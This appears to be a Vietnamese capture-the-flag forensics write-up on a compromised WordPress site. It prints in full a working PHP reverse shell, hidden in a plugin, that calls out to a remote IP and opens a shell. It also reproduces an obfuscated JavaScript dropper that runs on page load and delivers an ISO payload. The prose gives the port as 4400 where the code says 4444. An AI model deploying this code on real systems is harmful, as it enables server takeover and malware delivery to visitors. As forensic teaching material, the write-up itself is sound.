---
title: "Fake News"
description: "The Magic Informer is our school's newspaper. Our system administrator and teacher, Nick, maintain it. But according to him, his credentials leaked while..."
pubDate: 2026-04-02
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** một thư mục tên `html`
* **Description:** The Magic Informer là tờ báo của trường chúng tôi, do quản trị viên hệ thống kiêm giáo viên Nick phụ trách. Tuy nhiên theo anh ấy, thông tin đăng nhập đã bị lộ trong lúc chia sẻ màn hình trình bày một khóa học. Nhóm Dark Pointy Hats được cho là đã chiếm quyền truy cập vào The Magic Informer để dựng chiến dịch phishing nhắm vào sinh viên năm nhất. Với thư mục gốc của The Magic Informer được cung cấp, hãy điều tra xem chuyện gì đã xảy ra.
* **Hints:**   
    * Không có gợi ý

## 2. Investigation
### THE FIRST FLAG
Đề cho thư mục gốc của một trang `WordPress`, nên ta mở bằng `VSCode` để điều tra.

Đầu tiên, thư mục `plugins` là mục tiêu mình ưu tiên kiểm tra, vì trên WordPress khi cài các thành phần bên thứ ba, các script độc hại và backdoor thường xuất hiện ở đây để cấp quyền truy cập cho attacker vào môi trường WordPress.

Mình tìm thấy thư mục tại đường dẫn `html\wp-content\plugins\plugin-manager\plugin-manager.php`. Bên trong file có một chuỗi mã hóa base64 ẩn trong `eval`:

![](/images/posts/fake-news/2026-03-27_00-03.png)

Giải mã chuỗi trong CyberChef cho ra phần đầu tiên của flag: `HTB{C0m3_0n`

![](/images/posts/fake-news/2026-03-27_00-04.png)

```php
set_time_limit (0);
$VERSION = "1.0";
$ip = '77.74.198.52';  // CHANGE THIS
$port = 4444;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$part1 = "HTB{C0m3_0n";
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

//
// Daemonise ourself if possible to avoid zombies later
//

// pcntl_fork is hardly ever available, but will allow us to daemonise
// our php process and avoid zombies.  Worth a try...
if (function_exists('pcntl_fork')) {
	// Fork and have the parent process exit
	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  // Parent exits
	}

	// Make the current process a session leader
	// Will only succeed if we forked
	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

// Change to a safe directory
chdir("/");

// Remove any umask we inherited
umask(0);

//
// Do the reverse shell...
//

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

// Spawn shell process
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

// Set everything to non-blocking
// Reason: Occsionally reads will block, even though stream_select tells us they won't
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
	// Check for end of TCP connection
	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	// Check for end of STDOUT
	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	// Wait until a command is end down $sock, or some
	// command output is available on STDOUT or STDERR
	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	// If we can read from the TCP socket, send
	// data to process's STDIN
	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}

	// If we can read from the process's STDOUT
	// send data down tcp connection
	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	// If we can read from the process's STDERR
	// send data down tcp connection
	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

// Like print, but does nothing if we've daemonised ourself
// (I can't figure out how to redirect STDOUT like a proper daemon)
function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}
```

Có vẻ đoạn code này cố thiết lập một `Reverse Shell` từ server nạn nhân tới IP `77.74.198.52`, port `4400`.

Tuy nhiên mình không nghĩ đoạn code này còn làm gì thêm nữa nên bỏ qua script này.

### THE SECOND FLAG
Sau vài lượt lướt qua mấy file `php` không có gì đặc biệt, mình thấy một đoạn script JavaScript bị obfuscate trong `html\wp-blogs\2022\11\index.php`:

![](/images/posts/fake-news/2026-03-27_00-10.png)

Copy đoạn script ra và beautify nó trước khi thử deobfuscate:

![](/images/posts/fake-news/2026-03-27_00-10_1.png)

```js
(function (_0x1a4410, _0x4183eb) {
	var _0x4a1dd6 = _0x41f2, _0x445321 = _0x1a4410();
	while (!![]) {
		try {
			var _0x2d3cea = parseInt(_0x4a1dd6(477)) / 1 * (-parseInt(_0x4a1dd6(442)) / 2) + -parseInt(_0x4a1dd6(448)) / 3 + -parseInt(_0x4a1dd6(453)) / 4 + -parseInt(_0x4a1dd6(447)) / 5 * (parseInt(_0x4a1dd6(440)) / 6) + parseInt(_0x4a1dd6(474)) / 7 + parseInt(_0x4a1dd6(463)) / 8 * (parseInt(_0x4a1dd6(450)) / 9) + parseInt(_0x4a1dd6(458)) / 10 * (parseInt(_0x4a1dd6(441)) / 11);
			if (_0x2d3cea === _0x4183eb)
				break;
			else
				_0x445321['push'](_0x445321['shift']());
		} catch (_0x3b7d47) {
			_0x445321['push'](_0x445321['shift']());
		}
	}
}(_0x2568, 752834));

function base64ToArrayBuffer(_0x501839) {
	var _0x4d21b6 = _0x41f2, _0x41a59e = window[_0x4d21b6(446)](_0x501839), _0x4612ce = _0x41a59e[_0x4d21b6(460)], _0x29b7e1 = new Uint8Array(_0x4612ce);
	for (var _0x10c9ec = 0; _0x10c9ec < _0x4612ce; _0x10c9ec++) {
		_0x29b7e1[_0x10c9ec] = _0x41a59e[_0x4d21b6(439)](_0x10c9ec);
	}
	return _0x29b7e1;
}

function _0x41f2(_0xc50242, _0x11577a) {
	var _0x256885 = _0x2568();
	return _0x41f2 = function (_0x41f255, _0x2b0716) {
		_0x41f255 = _0x41f255 - 436;
		var _0x4c1e91 = _0x256885[_0x41f255];
		return _0x4c1e91;
	}, _0x41f2(_0xc50242, _0x11577a);
}

function itstime(_0x29f294, _0x2c4b0e) {
	var _0x2e5291 = _0x41f2, _0x3590d8 = new Uint8Array(_0x29f294);
	for (var _0x57ba00 = 0; _0x57ba00 < _0x3590d8['length']; _0x57ba00++) {
		k = _0x2c4b0e[_0x57ba00 % _0x2c4b0e[_0x2e5291(460)]], _0x3590d8[_0x57ba00] = _0x3590d8[_0x57ba00] ^ k[_0x2e5291(439)](0);
	}
	return _0x3590d8;
}
function _0x2568() {
	var _0x1af63a = [
		'Cxh5djBwRi4pQ0aKGVt3GXRaYQxuE2kVXUAwsDUZeDFeIEAFBHtrZGACMfIhNSVYQjg+en8hMTD2BSj/MTVABEE8RDQeH3V8hG0kt0dTKhV9dV4bIVx7KKADA65VcmshWR50OyMLIxybawf7OhoZcHwzP3xfHlVBphNqoV00JXVGHiMdAhopK5UHXf4YXT8TU3VBLkJxBAq7bXaiDR5hNx1UBj49MF05jjs4uFx7bUANHkNhHzQzdqMDN9gAAwY+LxoMdxkYOTmUCkOQRTUGb2VaMxkkXiI3lWFolSl1XiBOGHsTDXJtBZwCBqgdCjUyO1AOWUU4Ln7cLBv0dzMsfDolbQUGHlZm2yk0s2EXIQk8E2twEHQaG8FuOZMacQIuUHUEMTMfdxnJb...'
        // ...
		'839056yZMxxo'
	];
	_0x2568 = function () {
		return _0x1af63a;
	};
	return _0x2568();
}
var done = ![];
(function () {
	var _0x541d35 = _0x41f2;
	window[_0x541d35(438)] = function (_0x10f306) {
		var _0x38def1 = _0x541d35;
		if (!done) {
			// ...
			console[_0x38def1(437)](_0x2442a7), console[_0x38def1(437)](_0x195351);
			var _0x38a512 = new Blob([_0x195351], { 'type': _0x38def1(466) }), _0x562ab3 = document[_0x38def1(471)]('a');
			document['body']['appendChild'](_0x562ab3), _0x562ab3[_0x38def1(459)] = _0x38def1(462);
			var _0x324272 = window[_0x38def1(449)][_0x38def1(457)](_0x38a512);
			console['log'](_0x38a512), _0x562ab3['href'] = _0x324272, _0x562ab3[_0x38def1(451)] = _0x38def1(467), _0x562ab3[_0x38def1(455)](), done = !![];
		}
	};
}());
```

Đoạn JavaScript này bị obfuscate khá gắt. Tuy nhiên mình đã tốn vài giờ để giải mã được nó rồi. Ở đây mình kết hợp cả `Static Analysis` và `Dynamic Analysis`. Hãy phân tích từng phần của đoạn code:
1. Hàm `_0x2568` trả về một mảng chứa vài chuỗi đọc được và vài chuỗi không đọc được.
2. 
```js
(function (_0x1a4410, _0x4183eb) {
	var _0x4a1dd6 = _0x41f2, _0x445321 = _0x1a4410();
	while (!![]) {
		try {
			var _0x2d3cea = parseInt(_0x4a1dd6(477)) / 1 * (-parseInt(_0x4a1dd6(442)) / 2) + -parseInt(_0x4a1dd6(448)) / 3 + -parseInt(_0x4a1dd6(453)) / 4 + -parseInt(_0x4a1dd6(447)) / 5 * (parseInt(_0x4a1dd6(440)) / 6) + parseInt(_0x4a1dd6(474)) / 7 + parseInt(_0x4a1dd6(463)) / 8 * (parseInt(_0x4a1dd6(450)) / 9) + parseInt(_0x4a1dd6(458)) / 10 * (parseInt(_0x4a1dd6(441)) / 11);
			if (_0x2d3cea === _0x4183eb)
				break;
			else
				_0x445321['push'](_0x445321['shift']());
		} catch (_0x3b7d47) {
			_0x445321['push'](_0x445321['shift']());
		}
	}
}(_0x2568, 752834));
```
Hàm này được thực thi ngay khi script chạy. Nó gán mảng chuỗi mình vừa nhắc vào biến `_0x445321`, còn `_0x4a1dd6` là kết quả của hàm `_0x41f2`:

```js
function _0x41f2(_0xc50242, _0x11577a) {
	var _0x256885 = _0x2568();
	return _0x41f2 = function (_0x41f255, _0x2b0716) {
		_0x41f255 = _0x41f255 - 436;
		var _0x4c1e91 = _0x256885[_0x41f255];
		return _0x4c1e91;
	}, _0x41f2(_0xc50242, _0x11577a);
}
```
Hàm này cũng lấy mảng chuỗi làm đầu vào, nhưng hai dòng này khiến mình chú ý:
```js
_0x41f255 = _0x41f255 - 436;
var _0x4c1e91 = _0x256885[_0x41f255];
```

Nếu liên kết con số `436` này với hàm phía trên, nơi gọi rất nhiều `parseInt` với các tham số loanh quanh 400, rồi lấy số sau khi trừ đi làm index truy xuất mảng chuỗi để gán cho biến khác, ta nhận ra cần trừ `436` trước để ra đúng index thật trong mảng chuỗi.

Trong JavaScript, khi gọi `parseInt` trên một chuỗi bắt đầu bằng số nguyên thì hàm sẽ trả về số nguyên đó. Thao tác `shift` rồi `push` ở đây lấy phần tử đầu tiên ở index 0 đẩy ra cuối mảng, giống hệt `enqueue` và `dequeue` khi làm việc với queue trong C++.

3. Hàm `base64ToArrayBuffer` nhìn tên là biết chỉ chuyển một chuỗi base64 sang mảng byte.
4. Hàm `itstime` trông khá giống hàm base64. Nó cũng dùng `_0x41f2` để giấu index thật, nên mình dễ dàng tìm ra index `460` và `439` lần lượt là `length` và `charCodeAt`:

   ![](/images/posts/fake-news/2026-04-01_23-08.png) 

   * Deobfuscate hàm này:
   ```js
   function itstime(_0x29f294, _0x2c4b0e) {
	var _0x2e5291 = _0x41f2, _0x3590d8 = new Uint8Array(_0x29f294);
	for (var i = 0; i < _0x3590d8['length']; i++) {
		k = _0x2c4b0e[i % _0x2c4b0e[length]],
        _0x3590d8[i] = _0x3590d8[i] ^ k[charCodeAt](0);
	}
	return _0x3590d8;
   }
   ```
    * Ta tìm được chỗ hàm này được gọi: index `456` là `FlKLoA2q6A4UlkGFSjQh1gYJOEnD` có độ dài 27:
  
    ![](/images/posts/fake-news/2026-04-01_23-13.png)

    * Vậy hàm này sẽ tạo một mảng, biến `k` lặp lại từng ký tự từ index 0 đến 26 trong chuỗi `FlKLoA2q6A4UlkGFSjQh1gYJOEnD` (bằng `i % 27`), rồi từng byte trong mảng (`0x29f294`) được XOR với mã ASCII thập phân của `k`.
5. Hàm cuối cùng chỉ là gộp toàn bộ các hàm ta vừa phân tích ở trên lại; tuy nhiên hàm này sẽ tự động chạy ngay khi mở file vì cơ chế `Execution Sink` hay `Invoke Indicator` - trong JavaScript một hàm **IIFE (Immediately Invoked Function Expression)** sẽ có dạng như sau (shoutout to bksec):

```js
(function(){
// ....
}());
```

Vậy mình chỉ cần tách phần xử lý ra khỏi hàm này, thay vì thực thi payload độc hại thì ghi nó ra file để điều tra tiếp:

```js
// Add this line to the first line of the script to import fs
const fs = require('fs');
// Delete the last function and copy this to the end of the script
function test() {
	var _0x541d35 = _0x41f2;
		var _0x38def1 = _0x541d35;
		if (!done) {
            var _0x509442 = '', _0x25da02 = // Copy the long code in the last func here
        // We can delete the part document[], window[] since if you decode those lines it only to inject the output to a html body
        done = !![];
		}
	return _0x195351;
}

var data = test();
fs.writeFileSync('output', Buffer.from(data));
```

Sau khi có file `output`, ta kiểm tra xem nó là loại file gì:

![](/images/posts/fake-news/2026-04-02_00-32.png)

Là một ổ đĩa ISO; sau khi đổi tên thành `output.iso`, mình dùng FTK Imager để phân tích sâu hơn:

![](/images/posts/fake-news/2026-04-02_00-35.png)

Bên trong chỉ có một file `.exe`, mình trích xuất nó ra rồi dùng `strings` kết hợp `grep` để tìm part 2, và kết quả:

![](/images/posts/fake-news/2026-04-02_00-39.png)

## 3. Solution
1. **Kết quả:** Flag là `HTB{C0m3_0n_1t_w4s_t00_g00d_t0_b3_tru3}`


